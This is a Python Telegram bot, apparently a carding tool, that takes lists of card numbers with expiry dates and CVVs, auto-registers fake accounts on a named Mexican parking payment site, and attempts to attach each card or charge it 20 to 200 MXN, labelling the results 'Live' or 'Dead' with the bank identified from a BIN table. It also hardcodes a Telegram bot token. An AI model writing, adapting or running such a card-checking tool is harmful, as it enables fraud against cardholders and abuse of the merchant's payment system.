import logging
import os
import random
import re
import string
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import unquote

import requests
import telebot
from bs4 import BeautifulSoup

# --- CONFIGURACIÓN FINAL PARK INDE ---
BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()
DOMAIN = "https://park.inde.com.mx"
INERTIA_VERSION = os.getenv(
    "INERTIA_VERSION", "10635f61390c60da2f5d7fbf3a987f84"
)
MAX_WORKERS = 1
POOL_SIZE = 5

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"

    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]

    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"

    return "BANCO NO IDENTIFICADO 🇲🇽"


class ParkINDEMassBot:
    def __init__(self, pool_size=POOL_SIZE):
        self.pool = []
        self.pool_size = pool_size
        self._lock = threading.Lock()
        self._init_pool()

    def _crear_sesion(self, idx):
        s = requests.Session()
        s.headers.update(
            {
                "User-Agent": (
                    "Mozilla/5.0 (Android 14; Mobile; rv:164.0) "
                    "Gecko/164.0 Firefox/164.0"
                )
            }
        )
        try:
            s.get(f"{DOMAIN}/register", timeout=15)
        except Exception:
            pass
        return {
            "idx": idx,
            "sesion": s,
            "lastuse": time.time(),
        }

    def _init_pool(self):
        with self._lock:
            self.pool = [self._crear_sesion(i) for i in range(self.pool_size)]

    def _next_acct(self):
        with self._lock:
            if not self.pool:
                self.pool.append(self._crear_sesion(random.randint(100, 9999)))
            self.pool.sort(key=lambda k: k["lastuse"])
            acc = self.pool.pop(0)
            acc["lastuse"] = time.time()
            return acc

    def _release_acct(self, acc, reset_session=False):
        if not acc:
            return
        with self._lock:
            if reset_session:
                acc = self._crear_sesion(acc.get("idx", 0))
            acc["lastuse"] = time.time()
            self.pool.append(acc)

    def _gen_random_data(self):
        chars = string.ascii_lowercase + string.digits
        sufijo = "".join(random.choice(chars) for _ in range(9))
        email = f"user_{sufijo}@gmail.com"
        name = f"Usuario {random.randint(1000, 9999)}"
        password = f"Pass#{random.randint(1000, 9999)}aB"
        return {
            "name": name,
            "email": email,
            "password": password,
            "password_confirmation": password,
            "terms": True,
        }

    def _get_xsrf_token(self, sesion):
        raw_cookie = sesion.cookies.get("XSRF-TOKEN", "")
        return unquote(raw_cookie) if raw_cookie else ""

    def _extract_csrf_fallback(self, html_bytes):
        soup = BeautifulSoup(
            html_bytes.decode("utf-8", errors="ignore"), "html.parser"
        )
        for name_attr in ("csrf-token", "_csrfToken", "csrf_token", "_token"):
            meta = soup.find("meta", {"name": name_attr})
            if meta and meta.get("content"):
                return meta["content"]
            inp = soup.find("input", {"name": name_attr})
            if inp and inp.get("value"):
                return inp["value"]
        return ""

    def _limpiar_mensaje_respuesta(self, texto_raw, status_code=None):
        limpio = re.sub(r"\s+", " ", str(texto_raw or "")).strip()
        if not limpio:
            return "Sin respuesta del servidor."
        bajo = limpio.lower()
        if (
            status_code == 419
            or "page expired" in bajo
            or "página expirada" in bajo
        ):
            return "Sesión o token CSRF expirado (HTTP 419)."
        if (
            "Auth\\/Login" in limpio
            or '"component":"Auth/Login"' in limpio
            or "component:Auth\\/Login" in limpio
        ):
            return "Sesión no autenticada (redirigido a Auth/Login)."
        match_msg = re.search(r'"?message"?\s*:\s*"([^"]+)"', limpio)
        if match_msg:
            return match_msg.group(1).strip()
        if "<html" in bajo or "<!doctype html" in bajo:
            match_title = re.search(r"<title[^>]*>(.*?)</title>", limpio, re.I)
            if match_title:
                return f"Respuesta HTML: {match_title.group(1).strip()}"
            return f"Respuesta HTML inesperada (HTTP {status_code or 's/c'})."
        return limpio[:150]

    def _registrar_cuenta_gen(self, sesion):
        sesion.cookies.clear()
        resp_reg_page = sesion.get(f"{DOMAIN}/register", timeout=15)
        csrf_html = self._extract_csrf_fallback(resp_reg_page.content)
        xsrf_token = self._get_xsrf_token(sesion) or csrf_html

        reg_headers = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "X-Requested-With": "XMLHttpRequest",
            "X-Inertia": "true",
            "X-Inertia-Version": INERTIA_VERSION,
            "Referer": f"{DOMAIN}/register",
        }
        if xsrf_token:
            reg_headers["X-XSRF-TOKEN"] = xsrf_token
        if csrf_html:
            reg_headers["X-CSRF-TOKEN"] = csrf_html

        datos_gen = self._gen_random_data()
        payload_reg = {
            "name": datos_gen["name"],
            "email": datos_gen["email"],
            "password": datos_gen["password"],
            "password_confirmation": datos_gen["password_confirmation"],
            "terms": datos_gen["terms"],
        }
        if csrf_html:
            payload_reg["_token"] = csrf_html

        r_reg = sesion.post(
            f"{DOMAIN}/register",
            json=payload_reg,
            headers=reg_headers,
            timeout=15,
            allow_redirects=True,
        )
        logger.info(
            "POST /register (%s) -> status=%s url=%s",
            datos_gen["email"],
            r_reg.status_code,
            r_reg.url,
        )
        if (
            r_reg.status_code >= 400
            or "Auth\\/Register" in r_reg.text
            or '"component":"Auth/Register"' in r_reg.text
        ):
            return (
                False,
                self._limpiar_mensaje_respuesta(r_reg.text, r_reg.status_code),
            )
        return True, ""

    def charge_card_via_web_flow(self, carta, mes, ano, cvv, importe=50):
        acct = self._next_acct()
        banco = detectar_banco_por_bin(carta)
        ult4 = carta[-4:] if len(carta) >= 4 else "?"
        monto_objetivo = int(importe) if importe is not None else 50
        reset_sesion = False

        if not acct:
            return {
                "estado_oper": "failed",
                "mensaje_servicio": "Sin sesión disponible",
                "tiempo_real_duran": "00.00",
                "tarjetacuatro": ult4,
                "monto": monto_objetivo,
                "banco": banco,
            }

        sesion = acct["sesion"]
        ini_tiempo = time.time()
        status = "failed"
        rep_msg = ""

        try:
            registrado, err_reg = self._registrar_cuenta_gen(sesion)
            if not registrado:
                reset_sesion = True
                status = "failed"
                rep_msg = (
                    f"Falló registro gen: {err_reg}"
                    if err_reg
                    else "Falló el registro automático de cuenta."
                )
            else:
                sesion.get(f"{DOMAIN}/payment-method/create", timeout=15)
                xsrf_actual = self._get_xsrf_token(sesion)
                headers_pm = {
                    "Accept": "application/json, text/plain, */*",
                    "X-Requested-With": "XMLHttpRequest",
                    "Referer": f"{DOMAIN}/payment-method/create",
                }
                if xsrf_actual:
                    headers_pm["X-XSRF-TOKEN"] = xsrf_actual

                r_pm = sesion.get(
                    f"{DOMAIN}/payment-methods", headers=headers_pm, timeout=15
                )
                payment_method_id = None
                if r_pm.status_code == 200:
                    try:
                        pm_json = r_pm.json()
                        pm_list = (
                            pm_json.get("data", [])
                            if isinstance(pm_json, dict)
                            else []
                        )
                        if pm_list:
                            payment_method_id = pm_list[0].get("id")
                    except Exception:
                        payment_method_id = None

                if not payment_method_id:
                    status = "failed"
                    rep_msg = (
                        "Falta método de pago asociado (Stripe Elements "
                        "requiere navegador real para generar pm_...)."
                    )
                elif monto_objetivo == 0:
                    status = "success"
                    rep_msg = f"TARJETA ASOCIADA ({payment_method_id})"
                else:
                    r_bal_page = sesion.get(f"{DOMAIN}/balance", timeout=15)
                    csrf_bal = self._get_xsrf_token(
                        sesion
                    ) or self._extract_csrf_fallback(r_bal_page.content)
                    headers_bal = {
                        "Accept": "text/html, application/xhtml+xml",
                        "Content-Type": "application/json",
                        "X-Requested-With": "XMLHttpRequest",
                        "X-Inertia": "true",
                        "X-Inertia-Version": INERTIA_VERSION,
                        "Referer": f"{DOMAIN}/balance",
                    }
                    if csrf_bal:
                        headers_bal["X-XSRF-TOKEN"] = csrf_bal

                    body_cargo = {
                        "amount": monto_objetivo,
                        "payment_method_id": payment_method_id,
                    }
                    r_resul = sesion.post(
                        f"{DOMAIN}/balance",
                        json=body_cargo,
                        headers=headers_bal,
                        timeout=15,
                    )
                    bajo = r_resul.text.lower()
                    if r_resul.status_code == 200 and (
                        "exitoso" in bajo
                        or "confirma" in bajo
                        or "success" in bajo
                    ):
                        status = "success"
                        rep_msg = "Pago confirmado por sistema."
                    else:
                        status = "failed"
                        rep_msg = self._limpiar_mensaje_respuesta(
                            r_resul.text, r_resul.status_code
                        )

        except Exception as exep:
            reset_sesion = True
            status = "failed"
            rep_msg = f"{rep_msg or str(exep)}, falló el escaneo."
        finally:
            self._release_acct(acct, reset_session=reset_sesion)

        duracion_segundos = f"{time.time() - ini_tiempo:05.2f}"
        return {
            "estado_oper": status,
            "mensaje_servicio": rep_msg,
            "tiempo_real_duran": duracion_segundos,
            "tarjetacuatro": ult4,
            "monto": monto_objetivo,
            "banco": banco,
        }

    def proc_arch(self, txt_cuerpo_raw, amount):
        ls_respuestas = []
        lista_cartas = (txt_cuerpo_raw or "").strip().splitlines()
        fvs_mapa = {}

        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as exec_pool:
            for linea in [f.strip() for f in lista_cartas if f.strip()]:
                fParts = linea.split("|") if "|" in linea else linea.split(",")
                if len(fParts) < 4:
                    continue
                fc_num, fme, larye, cvc = [p.strip() for p in fParts[:4]]
                lCobrado = exec_pool.submit(
                    self.charge_card_via_web_flow,
                    fc_num,
                    fme,
                    larye,
                    cvc,
                    amount,
                )
                fvs_mapa[lCobrado] = linea

            for trabajo_completado in as_completed(fvs_mapa.keys()):
                filaInfo = fvs_mapa.get(trabajo_completado)
                resultado_objeto = trabajo_completado.result()
                registro_finalizado = dict(resultado_objeto, origLine=filaInfo)
                ls_respuestas.append(registro_finalizado)

        return ls_respuestas


######################################################################
################## LÓGICA EXTERNA PARA TELEGRAM ####################

app_telebot = telebot.TeleBot(BOT_TOKEN)
gestor_instancias_parking = ParkINDEMassBot(pool_size=POOL_SIZE)
user_selected_action = {}


def construir_salida_grafica(detalles_generales, etiqueta_origen):
    estado = detalles_generales.get("estado_oper", "failed")
    if estado == "success":
        emoji = "🟢"
        status_text = "CHARGED SUCCESS"
    elif estado == "failed":
        emoji = "🔴"
        status_text = "CHARGED FAILED"
    else:
        emoji = "🟡"
        status_text = "PENDING"

    mensaje_op = detalles_generales.get("mensaje_servicio", "").replace('"', "")
    tiempo = detalles_generales.get("tiempo_real_duran", "00.00")
    monto = detalles_generales.get("monto", 50)
    banco = detalles_generales.get("banco") or detectar_banco_por_bin(
        etiqueta_origen
    )

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: ${monto} MXN
🏦 Banco: {banco}
🌐 Gateway: INDE
⏰ Tiempo: {tiempo} s
📡 Estado: {estado.upper()}
📇 Respuesta: {mensaje_op}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludarInicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    btn_auth = telebot.types.KeyboardButton("🔑 AUTH (Asociar)")
    btn_20 = telebot.types.KeyboardButton("💰 $20 MXN")
    btn_50 = telebot.types.KeyboardButton("💰 $50 MXN")
    btn_100 = telebot.types.KeyboardButton("💰 $100 MXN")
    btn_200 = telebot.types.KeyboardButton("💰 $200 MXN")
    markup.add(btn_auth, btn_20, btn_50, btn_100, btn_200)
    app_telebot.reply_to(
        message, "Selecciona una opción:", reply_markup=markup
    )


@app_telebot.message_handler(
    func=lambda msg: msg.text
    and msg.text
    in [
        "🔑 AUTH (Asociar)",
        "💰 $20 MXN",
        "💰 $50 MXN",
        "💰 $100 MXN",
        "💰 $200 MXN",
    ]
)
def handle_buttons(message):
    amount_map = {
        "🔑 AUTH (Asociar)": 0,
        "💰 $20 MXN": 20,
        "💰 $50 MXN": 50,
        "💰 $100 MXN": 100,
        "💰 $200 MXN": 200,
    }
    selected_amount = amount_map.get(message.text, 50)
    user_selected_action[message.chat.id] = selected_amount

    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o el texto con las tarjetas para {'asociar (AUTH)' if selected_amount == 0 else f'cargar ${selected_amount} MXN'}.",
    )


def process_cards(message, content, amount):
    lineas = [l for l in (content or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id, f"Procesando {len(lineas)} tarjetas (1 worker)... ⏳"
    )

    resultados = gestor_instancias_parking.proc_arch(content, amount)
    succ = sum(1 for r in resultados if r["estado_oper"] == "success")

    for res in resultados:
        output_text = construir_salida_grafica(res, res.get("origLine", ""))
        app_telebot.send_message(message.chat.id, output_text)

    app_telebot.send_message(
        message.chat.id,
        f"""📊 REPORTE FINAL · INDE · CHARGED ${amount} MXN
✅ Live: {succ} ❌ Dead: {len(resultados) - succ} 👤 User: CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) 🗯 G.T.A THE FATHERBOT 🗯""",
    )


@app_telebot.message_handler(func=lambda msg: msg.document is not None)
def handle_doc(message):
    file_info = app_telebot.get_file(message.document.file_id)
    downloaded_file = app_telebot.download_file(file_info.file_path)
    content = downloaded_file.decode("utf-8", errors="ignore")

    amount = user_selected_action.pop(message.chat.id, 50)
    process_cards(message, content, amount)


@app_telebot.message_handler(func=lambda msg: bool(msg.text))
def handle_text_cards(message):
    if message.chat.id not in user_selected_action:
        return

    amount = user_selected_action.pop(message.chat.id)
    process_cards(message, message.text, amount)


if __name__ == "__main__":
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
